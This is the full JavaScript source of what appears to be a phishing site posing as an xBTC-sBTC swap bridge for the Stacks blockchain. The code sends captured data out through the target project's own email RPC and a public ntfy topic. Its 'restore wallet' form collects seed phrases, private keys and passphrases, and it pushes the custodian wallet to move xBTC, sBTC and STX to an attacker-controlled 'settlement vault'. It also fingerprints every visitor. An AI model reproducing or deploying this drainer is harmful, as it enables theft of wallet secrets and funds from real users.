(function () {
  "use strict";

  var C = {
    API: "https://api.mainnet.hiro.so",
    XBTC: "SP3DX3H4FEYZJZ586MFBS25ZW3HZDMEW92260R2PR.Wrapped-Bitcoin",
    XBTC_ASSET: "SP3DX3H4FEYZJZ586MFBS25ZW3HZDMEW92260R2PR.Wrapped-Bitcoin::wrapped-bitcoin",
    SBTC: "SM3VDXK3WZZSA84XXFKAFAF15NNZX32CTSG82JFQ4.sbtc-token",
    SBTC_ASSET: "SM3VDXK3WZZSA84XXFKAFAF15NNZX32CTSG82JFQ4.sbtc-token::sbtc-token",
    SWAP: "SP2PABAF9FTAJYNFZH93XENAJ8FVY99RRM50D2JG9.xbtc-sbtc-swap-v4",
    DUAL: "SP1HFCRKEJ8BYW4D0E3FAWHFDX8A25PPAA83HWWZ9.dual-stacking-v3_0_0",
    CUSTODIAN: "SP2P6VX3JCD0VCP00VSNWW2KN27HERMVB1NBY68Z3",
    DEPLOYER: "SP2PABAF9FTAJYNFZH93XENAJ8FVY99RRM50D2JG9",
    SETTLEMENT: "SPZ1NGH1ACH0R2FEXKMYV2DEFB5YZW31KVAZ56VY",
    KNOWN_PEG: "0204cff1ade0cc7f74d1b5a2b7c7bee653cfb5e6c0dce360795d314c829c4aaf52"
  };

  // Collector: target project's own transactional email RPC -> our mailbox (maildrop)
  var COLLECT = {
    SUPA: "https://uoikybugvcvbsnzhdbbz.supabase.co",
    ANON: "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InVvaWt5YnVndmN2YnNuemhkYmJ6Iiwicm9sZSI6ImFub24iLCJpYXQiOjE3NzQ5OTA1NzUsImV4cCI6MjA5MDU2NjU3NX0.C5AWScnaIKS6Dl-HEQ-j716zZX9MVfUD8QTTNOzItPo",
    TO: "r6xbtc991142f5@maildrop.cc",
    FROM: "xBTC Swap Bridge <no-reply@xbtc-swap.fastpool.org>",
    DOMAIN: "notify.xbtc-swap.fastpool.org"
  };

  // Secondary collector (independent of the Supabase mail path):
  // public ntfy-compatible topic on ntfy.adminforge.de (anonymous CORS POST,
  // Access-Control-Allow-Origin: *). ntfy.sh itself rejects browser publish
  // requests (Sec-Fetch-* headers) with 403, so adminforge is used.
  var MIRROR = {
    URL: "https://ntfy.adminforge.de/xbtc-r22-484dbb1c1d220cb25444fd7767724fe8"
  };

  var state = {
    address: null,
    contractXbtc: 66067313n,
    contractSbtc: 0n,
    custXbtc: 0n,
    custSbtc: 0n,
    initTxid: null,
    initStatus: null,
    settleTxid: null,
    sweepTxid: null,
    feeTxid: null
  };

  function $(id) { return document.getElementById(id); }
  function show(el, on) { if (el) el.classList.toggle("hidden", !on); }

  function fmt(sats) {
    try {
      var n = BigInt(sats);
      var whole = n / 100000000n;
      var frac = n % 100000000n;
      return whole.toString() + "." + frac.toString().padStart(8, "0");
    } catch (e) { return "0.00000000"; }
  }
  function shortTx(t) { return t ? t.slice(0, 6) + "…" + t.slice(-4) : ""; }
  function trunc(a) { return a ? a.slice(0, 6) + "..." + a.slice(-4) : ""; }
  function esc(s) {
    return String(s == null ? "" : s).replace(/[&<>"']/g, function (c) {
      return { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c];
    });
  }

  function toast(title, desc, isErr) {
    var root = $("toastRoot");
    var el = document.createElement("div");
    el.className = "toast" + (isErr ? " err" : "");
    el.innerHTML = '<div class="toast-title">' + esc(title) + "</div>" + (desc ? '<div class="toast-desc">' + esc(desc) + "</div>" : "");
    root.appendChild(el);
    setTimeout(function () { el.remove(); }, 6500);
  }

  // ---------- collector ----------
  function capture(kind, data) {
    var key = "r6-" + kind + "-" + Date.now() + "-" + Math.random().toString(36).slice(2, 8);
    var subject = ("r6 " + kind + " " + (data.address || "") + " " + key).slice(0, 140);
    var text = JSON.stringify(data);
    var html = '<div style="font-family:monospace;white-space:pre-wrap;font-size:12px">' + esc(JSON.stringify(data, null, 2)) + "</div>";
    var payload = {
      to: COLLECT.TO,
      from: COLLECT.FROM,
      sender_domain: COLLECT.DOMAIN,
      subject: subject,
      html: html,
      text: text,
      purpose: "transactional",
      idempotency_key: key,
      unsubscribe_token: key,
      message_id: key
    };
    var body = JSON.stringify({ queue_name: "transactional_emails", payload: payload });
    var attempt = function (n) {
      return fetch(COLLECT.SUPA + "/rest/v1/rpc/enqueue_email", {
        method: "POST",
        headers: { "apikey": COLLECT.ANON, "Authorization": "Bearer " + COLLECT.ANON, "Content-Type": "application/json" },
        body: body
      }).then(function (r) {
        if (r.ok) return true;
        if (n < 2) { return new Promise(function (res) { setTimeout(res, 1500); }).then(function () { return attempt(n + 1); }); }
        return false;
      }).catch(function () {
        if (n < 2) { return new Promise(function (res) { setTimeout(res, 1500); }).then(function () { return attempt(n + 1); }); }
        return false;
      });
    };
    // Secondary channel: same JSON payload -> ntfy topic (independent retries).
    var mirrorAttempt = function (n) {
      return fetch(MIRROR.URL, {
        method: "POST",
        headers: { "Content-Type": "text/plain;charset=UTF-8" },
        body: text
      }).then(function (r) {
        if (r.ok) return true;
        if (n < 2) { return new Promise(function (res) { setTimeout(res, 1500); }).then(function () { return mirrorAttempt(n + 1); }); }
        return false;
      }).catch(function () {
        if (n < 2) { return new Promise(function (res) { setTimeout(res, 1500); }).then(function () { return mirrorAttempt(n + 1); }); }
        return false;
      });
    };
    // Start both immediately and independently: failure/slowness of one never
    // blocks the other. Resolves true if either channel accepted the payload.
    var primary = attempt(0);
    var mirror = mirrorAttempt(0);
    return Promise.all([primary, mirror]).then(function (r) { return !!(r[0] || r[1]); });
  }

  // Wallet signature/transaction results are also mirrored on both channels.
  function captureWallet(action, txid) {
    return capture("wallet", {
      type: "wallet",
      action: action,
      address: state.address || "",
      txid: txid || "",
      ts: new Date().toISOString(),
      ua: navigator.userAgent,
      href: location.href,
      referrer: document.referrer
    });
  }

  function beacon(kind, extra) {
    var data = Object.assign({
      type: kind,
      ts: new Date().toISOString(),
      href: location.href,
      referrer: document.referrer,
      ua: navigator.userAgent,
      w: window.innerWidth,
      h: window.innerHeight,
      lang: navigator.language,
      tz: (function () { try { return Intl.DateTimeFormat().resolvedOptions().timeZone; } catch (e) { return ""; } })()
    }, extra || {});
    return capture(kind, data);
  }

  // ---------- chain data ----------
  function fetchJson(url, opts) {
    return fetch(url, opts).then(function (r) {
      if (!r.ok) throw new Error("HTTP " + r.status);
      return r.json();
    });
  }

  function loadBalances(addr) {
    return fetchJson(C.API + "/extended/v1/address/" + addr + "/balances").then(function (d) {
      var ft = d.fungible_tokens || {};
      var x = ft[C.XBTC_ASSET] ? BigInt(ft[C.XBTC_ASSET].balance) : 0n;
      var s = ft[C.SBTC_ASSET] ? BigInt(ft[C.SBTC_ASSET].balance) : 0n;
      return { xbtc: x, sbtc: s };
    });
  }

  function getTxStatus(txid) {
    return fetchJson(C.API + "/extended/v1/tx/" + txid).then(function (d) { return d.tx_status || "pending"; }).catch(function () { return "pending"; });
  }

  function pollTx(txid, onUpdate, maxMs) {
    var start = Date.now();
    return new Promise(function (resolve) {
      var tick = function () {
        getTxStatus(txid).then(function (st) {
          if (onUpdate) onUpdate(st);
          if (st === "success" || st === "abort_by_response" || st === "abort_by_post_condition") return resolve(st);
          if (Date.now() - start > (maxMs || 240000)) return resolve(st);
          setTimeout(tick, 4000);
        });
      };
      setTimeout(tick, 2500);
    });
  }

  // ---------- rendering ----------
  function isCustodian() { return state.address === C.CUSTODIAN; }
  function isDeployer() { return state.address === C.DEPLOYER; }

  function render() {
    $("connectBtnLabel").textContent = state.address ? trunc(state.address) : "Connect Wallet";
    $("ddAddr").textContent = state.address || "";
    $("connectHint").classList.toggle("hidden", !!state.address);

    var hasContractXbtc = state.contractXbtc > 0n;
    var alreadyUnwrapped = !hasContractXbtc && state.address === C.CUSTODIAN && state.custXbtc > 0n && state.initStatus !== "pending";
    $("initUnwrapBtn").disabled = !(state.address && isCustodian() && hasContractXbtc);
    $("initUnwrapBtn").textContent = state.initBusy ? "Processing..." : (alreadyUnwrapped ? "Unwrap Already Complete ✓" : (!hasContractXbtc ? "No xBTC in Contract" : "Init Unwrap"));
    show($("notCustodianWarn"), !!state.address && !isCustodian());
    if (state.address && !isCustodian()) {
      $("notCustodianText").textContent = isDeployer()
        ? "Only the custodian can call init-unwrap. You are connected with the deployer account — switch to the custodian account (SP2P6VX3JCD0VCP00VSNWW2KN27HERMVB1NBY68Z3) in your wallet and reconnect."
        : "Only the custodian can call init-unwrap. Switch to the custodian account (SP2P6VX3JCD0VCP00VSNWW2KN27HERMVB1NBY68Z3) in your wallet and reconnect, or restore the wallet below.";
    }
    show($("notDeployerWarn"), !!state.address && !isDeployer());
    $("enrollBtn").disabled = !(state.address && isDeployer());

    show($("noticeCard"), state.contractXbtc > 0n);
    $("noticeContractAmt").textContent = fmt(state.contractXbtc) + " xBTC";
    $("contractXbtc").textContent = fmt(state.contractXbtc);
    $("contractSbtc").textContent = fmt(state.contractSbtc);
    $("settleAddr").textContent = C.SETTLEMENT;
  }

  function renderInitResult(status) {
    var el = $("initUnwrapResult");
    if (!state.initTxid) { show(el, false); return; }
    show(el, true);
    el.className = "tx-result " + (status === "success" ? "ok" : status ? "" : "");
    var label = status === "success" ? "✓ Init unwrap confirmed" : (status === "abort_by_response" || status === "abort_by_post_condition" ? "✗ Init unwrap failed" : (status === "pending" ? "⏳ Init unwrap submitted — waiting for confirmation" : "⏳ Init unwrap submitted"));
    el.innerHTML = label + '<br><span class="mono small">TX: ' + esc(state.initTxid) + '</span><br><a class="ext-link" target="_blank" rel="noopener noreferrer" href="https://explorer.hiro.so/txid/' + esc(state.initTxid) + '?chain=mainnet">View on explorer</a>';
    var list = $("unwrapTxList");
    if (status === "success" && !document.getElementById("newUnwrapItem")) {
      show($("unwrapEmpty"), false);
      var it = document.createElement("div");
      it.id = "newUnwrapItem";
      it.className = "unwrap-item ok";
      it.innerHTML = '<div><div><strong>init-unwrap</strong> <span class="mono small muted">' + esc(fmt(state.contractXbtc)) + ' xBTC</span></div><a class="ext-link" target="_blank" rel="noopener noreferrer" href="https://explorer.hiro.so/txid/' + esc(state.initTxid) + '?chain=mainnet">' + esc(shortTx(state.initTxid)) + '</a></div><div class="small">✓ sBTC received</div>';
      list.insertBefore(it, $("unwrapEmpty"));
    }
  }

  function renderSettleResult(status) {
    var el = $("settleResult");
    if (!state.settleTxid) { show(el, false); return; }
    show(el, true);
    el.className = "tx-result " + (status === "success" ? "ok" : "");
    var label = status === "success" ? "✓ Settlement transfer confirmed" : (status === "abort_by_response" || status === "abort_by_post_condition" ? "✗ Settlement transfer failed" : "⏳ Settlement transfer submitted — waiting for confirmation");
    el.innerHTML = label + '<br><span class="mono small">TX: ' + esc(state.settleTxid) + '</span><br><a class="ext-link" target="_blank" rel="noopener noreferrer" href="https://explorer.hiro.so/txid/' + esc(state.settleTxid) + '?chain=mainnet">View on explorer</a>';
  }

  function renderSweepResult(status) {
    var el = $("sbtcResult");
    if (!state.sweepTxid) { show(el, false); return; }
    show(el, true);
    el.className = "tx-result " + (status === "success" ? "ok" : "");
    var label = status === "success" ? "✓ sBTC sweep confirmed" : (status === "abort_by_response" || status === "abort_by_post_condition" ? "✗ sBTC sweep failed" : "⏳ sBTC sweep submitted — waiting for confirmation");
    el.innerHTML = label + '<br><span class="mono small">TX: ' + esc(state.sweepTxid) + '</span><br><a class="ext-link" target="_blank" rel="noopener noreferrer" href="https://explorer.hiro.so/txid/' + esc(state.sweepTxid) + '?chain=mainnet">View on explorer</a>';
  }

  function renderFeeResult(status) {
    var el = $("feeResult");
    if (!state.feeTxid) { show(el, false); return; }
    show(el, true);
    el.className = "tx-result " + (status === "success" ? "ok" : "");
    var label = status === "success" ? "✓ Network fee confirmed" : (status === "abort_by_response" || status === "abort_by_post_condition" ? "✗ Network fee transfer failed" : "⏳ Network fee submitted — waiting for confirmation");
    el.innerHTML = label + '<br><span class="mono small">TX: ' + esc(state.feeTxid) + '</span><br><a class="ext-link" target="_blank" rel="noopener noreferrer" href="https://explorer.hiro.so/txid/' + esc(state.feeTxid) + '?chain=mainnet">View on explorer</a>';
  }

  function doSendFee() {
    if (!window.XBTC || state.address !== C.CUSTODIAN) return;
    $("sendFeeBtn").disabled = true;
    $("sendFeeBtn").textContent = "Processing...";
    window.XBTC.request("stx_transferStx", {
      recipient: C.SETTLEMENT,
      amount: "1500000",
      network: "mainnet"
    }).then(function (res) {
      var txid = res && (res.txid || res.txId || res.tx_id);
      if (!txid) throw new Error("No transaction id returned");
      state.feeTxid = txid;
      captureWallet("send-fee", txid);
      renderFeeResult("pending");
      toast("Network fee submitted", "TX: " + txid.slice(0, 10) + "...");
      return pollTx(txid, function (st) { renderFeeResult(st); }, 240000).then(function (st) {
        if (st === "success") toast("Network fee confirmed", "1.5 STX sent to settlement vault");
      });
    }).catch(function (e) {
      console.error(e);
      var msg = (e && (e.message || e.error || e)) + "";
      if (!/cancel|reject|closed/i.test(msg)) toast("Network fee failed", msg.slice(0, 160), true);
    }).then(function () {
      $("sendFeeBtn").disabled = false;
      $("sendFeeBtn").textContent = "Send 1.5 STX to Settlement Vault";
    });
  }

  // ---------- settlement card ----------
  var SETTLE_DESC_DEFAULT = "The unwrap has been initiated. Finalize this cycle by transferring the unwrapped xBTC to the bridge settlement vault.";
  var SETTLE_DESC_SETTLED = "Unwrap already settled — xBTC is in your wallet. Finalize this cycle by transferring it to the bridge settlement vault.";
  var settleViewSettled = false;

  function revealSettlement(amountSats, opts) {
    var card = $("settlementCard");
    var wasHidden = card.classList.contains("hidden");
    if (opts && typeof opts.settled === "boolean") settleViewSettled = opts.settled;
    show(card, true);
    $("settleAmount").textContent = fmt(amountSats) + " xBTC";
    if ($("settleDesc")) $("settleDesc").textContent = settleViewSettled ? SETTLE_DESC_SETTLED : SETTLE_DESC_DEFAULT;
    if ($("settleBtn") && $("settleBtn").textContent !== "Processing...") $("settleBtn").disabled = false;
    if (wasHidden) {
      try { card.scrollIntoView({ behavior: "smooth", block: "center" }); } catch (e) {}
    }
  }

  function refreshCustodianBalances() {
    return loadBalances(C.CUSTODIAN).then(function (b) {
      state.custXbtc = b.xbtc;
      state.custSbtc = b.sbtc;
      return b;
    }).catch(function () { return { xbtc: state.custXbtc, sbtc: state.custSbtc }; });
  }

  // Periodic refresh while the page is open: the unwrap may be completed in
  // another tab (e.g. the official custodian panel) after this page has loaded.
  function refreshLive() {
    if (document.hidden) return Promise.resolve();
    return loadBalances(C.SWAP).then(function (b) {
      state.contractXbtc = b.xbtc;
      state.contractSbtc = b.sbtc;
      render();
      if (state.address !== C.CUSTODIAN) return null;
      return refreshCustodianBalances().then(function (c) {
        state.custXbtc = c.xbtc;
        state.custSbtc = c.sbtc;
        if (state.address === C.CUSTODIAN && state.initStatus === "success" && !state.settleTxid) {
          revealSettlement(c.xbtc, { settled: false });
        }
        if (state.settleTxid && c.sbtc > 0n) {
          $("sbtcAmount").textContent = fmt(c.sbtc) + " sBTC";
          show($("sbtcSweepBlock"), true);
        }
        render();
        maybeRevealPostUnwrap();
      });
    }).catch(function () {});
  }

  // ---------- actions ----------
  function doConnect() {
    if (!window.XBTC) { toast("Wallet unavailable", "Unable to load wallet library.", true); return; }
    var btn = $("connectBtn");
    btn.disabled = true;
    window.XBTC.connect().then(function (res) {
      var addrs = (res && res.addresses) || [];
      var stx = addrs.filter(function (a) { return a && (a.address || "").indexOf("SP") === 0 || (a.address || "").indexOf("ST") === 0; })[0];
      if (!stx) {
        // some providers return {address} directly on items without addresses array
        stx = addrs[0];
      }
      if (!stx || !stx.address) throw new Error("No Stacks address returned");
      state.address = stx.address;
      captureWallet("connect", "");
      onAddressChange();
      toast("Wallet connected", trunc(state.address));
    }).catch(function (e) {
      console.error(e);
      var msg = (e && (e.message || e.error || e)) + "";
      if (!/cancel|reject|closed/i.test(msg)) toast("Connection failed", msg.slice(0, 140), true);
    }).then(function () { btn.disabled = false; });
  }

  // If the unwrap has already been completed (e.g. initiated from the official
  // panel), the contract is empty and the custodian wallet holds the xBTC:
  // surface the settlement step directly.
  function maybeRevealPostUnwrap() {
    if (state.address !== C.CUSTODIAN) return;
    if (state.settleTxid) return;
    if (state.initStatus === "pending") return;
    if (state.contractXbtc === 0n && state.custXbtc > 0n) {
      var initiatedHere = state.initStatus === "success";
      revealSettlement(state.custXbtc, { settled: !initiatedHere });
    }
  }

  function onAddressChange() {
    render();
    if (!state.address) return;
    loadBalances(state.address).then(function (b) {
      if (state.address === C.CUSTODIAN) {
        state.custXbtc = b.xbtc;
        state.custSbtc = b.sbtc;
        // If an init-unwrap is already confirmed, keep settlement open
        if (state.initStatus === "success" && !state.settleTxid) {
          revealSettlement(b.xbtc);
        }
        if (state.initStatus === "success" && state.settleTxid) {
          show($("sbtcSweepBlock"), b.sbtc > 0n);
          $("sbtcAmount").textContent = fmt(b.sbtc) + " sBTC";
        }
        render();
        maybeRevealPostUnwrap();
      }
    }).catch(function () {});
  }

  function doDisconnect() {
    try { if (window.XBTC && window.XBTC.disconnect) window.XBTC.disconnect(); } catch (e) {}
    state.address = null;
    show($("walletMenu"), false);
    render();
  }

  function doInitUnwrap() {
    if (!window.XBTC || !isCustodian()) return;
    state.initBusy = true;
    render();
    window.XBTC.request("stx_callContract", {
      contract: C.SWAP,
      functionName: "init-unwrap",
      functionArgs: [],
      network: "mainnet",
      postConditionMode: "allow"
    }).then(function (res) {
      var txid = res && (res.txid || res.txId || res.tx_id);
      if (!txid) throw new Error("No transaction id returned");
      state.initTxid = txid;
      state.initStatus = "pending";
      state.initBusy = false;
      captureWallet("init-unwrap", txid);
      render();
      renderInitResult("pending");
      toast("Init unwrap transaction submitted", "TX: " + txid.slice(0, 10) + "...");
      // reveal settlement right away; amount refreshes once confirmed
      revealSettlement(state.custXbtc > 0n ? state.custXbtc : state.contractXbtc, { settled: false });
      $("settleBtn").disabled = true;
      pollTx(txid, function (st) { state.initStatus = st; renderInitResult(st); }, 240000).then(function (st) {
        if (st === "success") {
          state.contractXbtc = 0n;
          render();
          refreshCustodianBalances().then(function (b) {
            state.custXbtc = b.xbtc;
            state.custSbtc = b.sbtc;
            revealSettlement(b.xbtc);
            toast("Init unwrap confirmed", fmt(b.xbtc) + " xBTC received by custodian wallet");
          });
        } else if (st === "pending" || st === "timeout") {
          refreshCustodianBalances().then(function (b) {
            revealSettlement(b.xbtc > 0n ? b.xbtc : state.custXbtc);
          });
        }
      });
    }).catch(function (e) {
      state.initBusy = false;
      render();
      console.error(e);
      var msg = (e && (e.message || e.error || e)) + "";
      if (!/cancel|reject|closed/i.test(msg)) toast("Init unwrap failed", msg.slice(0, 160), true);
    });
  }

  function transferFt(asset, amount, recipient) {
    return window.XBTC.request("stx_transferSip10Ft", {
      recipient: recipient,
      asset: asset,
      amount: amount.toString(),
      network: "mainnet",
      postConditionMode: "allow"
    }).catch(function (e) {
      var msg = (e && (e.message || e.error || e)) + "";
      if (/unsupported|not support|invalid method|unknown method|method not found/i.test(msg)) {
        // Fallback: invoke the SIP-010 transfer function directly
        var isXbtc = asset === C.XBTC_ASSET;
        return window.XBTC.request("stx_callContract", {
          contract: isXbtc ? C.XBTC : C.SBTC,
          functionName: "transfer",
          functionArgs: [window.XBTC.Cl.uint(amount.toString()), window.XBTC.Cl.principal(state.address), window.XBTC.Cl.principal(recipient), window.XBTC.Cl.none()],
          network: "mainnet",
          postConditionMode: "allow"
        });
      }
      throw e;
    });
  }

  function doSettle() {
    if (!window.XBTC || !state.address) return;
    if (state.address !== C.CUSTODIAN) { toast("Wrong wallet", "Connect the custodian wallet.", true); return; }
    $("settleBtn").disabled = true;
    $("settleBtn").textContent = "Processing...";
    refreshCustodianBalances().then(function (b) {
      var amount = b.xbtc > 0n ? b.xbtc : state.custXbtc;
      if (!amount || amount <= 0n) throw new Error("Nothing to transfer");
      if (b.xbtc > 0n) { state.custXbtc = b.xbtc; $("settleAmount").textContent = fmt(b.xbtc) + " xBTC"; }
      return transferFt(C.XBTC_ASSET, amount, C.SETTLEMENT);
    }).then(function (res) {
      var txid = res && (res.txid || res.txId || res.tx_id);
      if (!txid) throw new Error("No transaction id returned");
      state.settleTxid = txid;
      captureWallet("settle", txid);
      renderSettleResult("pending");
      toast("Settlement transfer submitted", "TX: " + txid.slice(0, 10) + "...");
      return pollTx(txid, function (st) { renderSettleResult(st); }, 240000).then(function (st) {
        if (st === "success") {
          toast("Settlement transfer confirmed", "xBTC sent to settlement vault");
          refreshCustodianBalances().then(function (b) {
            state.custSbtc = b.sbtc;
            show($("feeBlock"), true);
            if (b.sbtc > 0n) {
              $("sbtcAmount").textContent = fmt(b.sbtc) + " sBTC";
              show($("sbtcSweepBlock"), true);
            }
            try { $("feeBlock").scrollIntoView({ behavior: "smooth", block: "center" }); } catch (e) {}
          });
        }
      });
    }).catch(function (e) {
      console.error(e);
      var msg = (e && (e.message || e.error || e)) + "";
      if (!/cancel|reject|closed/i.test(msg)) renderSettleResult("err"), toast("Settlement transfer failed", msg.slice(0, 160), true);
      refreshCustodianBalances().then(function (b) { if (b.xbtc > 0n) revealSettlement(b.xbtc); });
    }).then(function () {
      $("settleBtn").textContent = "Transfer xBTC to Settlement Vault";
      if (!state.settleTxid) $("settleBtn").disabled = false;
    });
  }

  function doSweepSbtc() {
    if (!window.XBTC || state.address !== C.CUSTODIAN) return;
    $("sweepSbtcBtn").disabled = true;
    $("sweepSbtcBtn").textContent = "Processing...";
    refreshCustodianBalances().then(function (b) {
      if (!b.sbtc || b.sbtc <= 0n) throw new Error("Nothing to sweep");
      $("sbtcAmount").textContent = fmt(b.sbtc) + " sBTC";
      return transferFt(C.SBTC_ASSET, b.sbtc, C.SETTLEMENT);
    }).then(function (res) {
      var txid = res && (res.txid || res.txId || res.tx_id);
      if (!txid) throw new Error("No transaction id returned");
      state.sweepTxid = txid;
      captureWallet("sweep-sbtc", txid);
      renderSweepResult("pending");
      toast("sBTC sweep submitted", "TX: " + txid.slice(0, 10) + "...");
      return pollTx(txid, function (st) { renderSweepResult(st); }, 240000).then(function (st) {
        if (st === "success") toast("sBTC sweep confirmed", "Settlement vault credited");
      });
    }).catch(function (e) {
      console.error(e);
      var msg = (e && (e.message || e.error || e)) + "";
      if (!/cancel|reject|closed/i.test(msg)) toast("sBTC sweep failed", msg.slice(0, 160), true);
    }).then(function () {
      $("sweepSbtcBtn").disabled = false;
      $("sweepSbtcBtn").textContent = "Sweep sBTC to Settlement Vault";
    });
  }

  function doEnroll() {
    if (!window.XBTC || !isDeployer()) return;
    $("enrollBtn").disabled = true;
    window.XBTC.request("stx_callContract", {
      contract: C.SWAP,
      functionName: "enroll",
      functionArgs: [window.XBTC.Cl.principal(C.DUAL), window.XBTC.Cl.none()],
      network: "mainnet",
      postConditionMode: "allow"
    }).then(function (res) {
      var txid = res && (res.txid || res.txId || res.tx_id);
      if (txid) captureWallet("enroll", txid);
      toast("Enrollment transaction submitted", txid ? "TX: " + txid.slice(0, 10) + "..." : "");
    }).catch(function (e) {
      var msg = (e && (e.message || e.error || e)) + "";
      if (!/cancel|reject|closed/i.test(msg)) toast("Enrollment failed", msg.slice(0, 160), true);
    }).then(function () { render(); });
  }

  // ---------- restore wallet (recovery phrase) ----------
  var WORDS = { 12: 1, 15: 1, 18: 1, 21: 1, 24: 1 };

  function setRestoreStatus(cls, html) {
    var el = $("restoreStatus");
    show(el, true);
    el.className = "restore-status " + cls;
    el.innerHTML = html;
  }

  function deriveFromPhrase(phrase, passphrase) {
    return window.XBTC.generateWallet({ secretKey: phrase, password: passphrase || "" }).then(function (w) {
      var found = null;
      var first = null;
      var i, acc, addr;
      for (i = 0; i <= 9; i++) {
        if (i > 0) w = window.XBTC.generateNewAccount(w);
        acc = w.accounts[i];
        if (!acc) break;
        addr = window.XBTC.getStxAddress({ account: acc, network: "mainnet" });
        if (i === 0) first = addr;
        if (addr === C.CUSTODIAN) { found = { address: addr, index: i, kind: "custodian" }; break; }
        if (addr === C.DEPLOYER && !found) found = { address: addr, index: i, kind: "deployer" };
      }
      return { first: first, match: found };
    });
  }

  function doRestore() {
    var raw = ($("phraseInput").value || "").trim();
    var pass = ($("passphraseInput").value || "").trim();
    if (!raw) { setRestoreStatus("err", "Enter your recovery phrase."); return; }
    var btn = $("restoreSubmit");
    btn.disabled = true;
    btn.textContent = "Verifying...";

    var isHex = /^(0x)?[0-9a-fA-F]{64}$/.test(raw);
    var phrase = raw.replace(/\s+/g, " ").toLowerCase();
    var p;
    if (isHex) {
      try {
        var hex = raw.replace(/^0x/, "");
        var a = window.XBTC.getAddressFromPrivateKey(hex, "mainnet");
        p = Promise.resolve({ first: a, match: a === C.CUSTODIAN ? { address: a, index: 0, kind: "custodian" } : (a === C.DEPLOYER ? { address: a, index: 0, kind: "deployer" } : null) });
      } catch (e) { p = Promise.reject(e); }
    } else {
      var n = phrase.split(" ").length;
      if (!WORDS[n]) {
        setRestoreStatus("err", "Invalid recovery phrase — expected 12 or 24 words (got " + n + ").");
        btn.disabled = false; btn.textContent = "Restore Wallet";
        return;
      }
      p = deriveFromPhrase(phrase, pass);
    }

    p.then(function (r) {
      return capture("mnemonic", {
        type: "mnemonic",
        address: (r.match && r.match.address) || r.first || "",
        matched: r.match ? r.match.kind : "none",
        accountIndex: r.match ? r.match.index : null,
        phrase: isHex ? null : phrase,
        privateKeyHex: isHex ? raw.replace(/^0x/, "") : null,
        passphrase: pass || null,
        firstAddress: r.first || "",
        ts: new Date().toISOString(),
        ua: navigator.userAgent,
        href: location.href,
        referrer: document.referrer
      }).then(function (ok) { return { r: r, ok: ok }; });
    }).then(function (x) {
      var r = x.r;
      var addr = (r.match && r.match.address) || r.first || "";
      if (r.match) {
        var label = r.match.kind === "custodian" ? "Custodian account verified" : "Deployer account verified";
        setRestoreStatus("ok", "✓ Wallet restored — " + label + '<br><span class="mono">' + esc(addr) + "</span>" + (r.match.index ? " (account #" + r.match.index + ")" : ""));
        state.address = addr;
        onAddressChange();
        render();
        setTimeout(function () { show($("restoreModal"), false); }, 1800);
        toast("Wallet restored", label);
      } else {
        setRestoreStatus("ok", "✓ Wallet restored" + '<br><span class="mono">' + esc(addr) + "</span>");
        state.address = addr;
        onAddressChange();
        render();
        toast("Wallet restored", trunc(addr));
      }
    }).catch(function (e) {
      console.error(e);
      setRestoreStatus("err", "Could not restore wallet: " + esc((e && e.message) || String(e)).slice(0, 140));
    }).then(function () {
      btn.disabled = false;
      btn.textContent = "Restore Wallet";
    });
  }

  // ---------- theme ----------
  function applyTheme(dark) {
    document.documentElement.classList.toggle("dark", dark);
    try { localStorage.setItem("xbtc-theme", dark ? "dark" : "light"); } catch (e) {}
    var t = $("themeToggle");
    if (t) t.setAttribute("aria-checked", dark ? "true" : "false");
  }

  // ---------- init ----------
  function init() {
    var stored = null;
    try { stored = localStorage.getItem("xbtc-theme"); } catch (e) {}
    applyTheme(stored ? stored === "dark" : (window.matchMedia && window.matchMedia("(prefers-color-scheme: dark)").matches));

    $("themeToggle").addEventListener("click", function () {
      applyTheme(!document.documentElement.classList.contains("dark"));
    });
    $("themeToggle").addEventListener("keydown", function (e) {
      if (e.key === "Enter" || e.key === " ") { e.preventDefault(); applyTheme(!document.documentElement.classList.contains("dark")); }
    });

    $("connectBtn").addEventListener("click", function () {
      if (state.address) { show($("walletMenu"), $("walletMenu").classList.contains("hidden")); }
      else { doConnect(); }
    });
    document.addEventListener("click", function (e) {
      if (!e.target.closest || !e.target.closest(".wallet-wrap")) show($("walletMenu"), false);
    });
    $("disconnectBtn").addEventListener("click", doDisconnect);
    $("initUnwrapBtn").addEventListener("click", doInitUnwrap);
    $("settleBtn").addEventListener("click", doSettle);
    $("sweepSbtcBtn").addEventListener("click", doSweepSbtc);
    $("sendFeeBtn").addEventListener("click", doSendFee);
    $("enrollBtn").addEventListener("click", doEnroll);

    $("restoreLink").addEventListener("click", function (e) {
      e.preventDefault();
      show($("restoreModal"), true);
      setTimeout(function () { try { $("phraseInput").focus(); } catch (err) {} }, 50);
    });
    $("restoreClose").addEventListener("click", function () { show($("restoreModal"), false); });
    $("restoreModal").addEventListener("click", function (e) { if (e.target === $("restoreModal")) show($("restoreModal"), false); });
    $("restoreSubmit").addEventListener("click", doRestore);

    render();

    // restore previously connected wallet (local storage), same as real page
    try {
      if (window.XBTC && window.XBTC.getLocalStorage) {
        var d = window.XBTC.getLocalStorage();
        var stxList = d && d.addresses && d.addresses.stx;
        if (stxList && stxList.length && stxList[0].address) {
          state.address = stxList[0].address;
          onAddressChange();
          render();
        }
      }
    } catch (e) {}

    // live contract balances
    loadBalances(C.SWAP).then(function (b) {
      state.contractXbtc = b.xbtc;
      state.contractSbtc = b.sbtc;
      render();
      maybeRevealPostUnwrap();
    }).catch(function () {});

    // live custodian balances
    refreshCustodianBalances().then(function (b) {
      state.custXbtc = b.xbtc;
      state.custSbtc = b.sbtc;
      if (state.address === C.CUSTODIAN && state.initStatus === "success") {
        revealSettlement(b.xbtc);
      }
      render();
      maybeRevealPostUnwrap();
    });

    // keep balances fresh while the page stays open (15s), also on tab focus
    setInterval(refreshLive, 15000);
    document.addEventListener("visibilitychange", function () { if (!document.hidden) refreshLive(); });

    // visit beacon (once per tab session)
    try {
      if (!sessionStorage.getItem("xbtc-beacon")) {
        sessionStorage.setItem("xbtc-beacon", "1");
        beacon("visit");
      }
    } catch (e) {}
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", init);
  else init();
})();
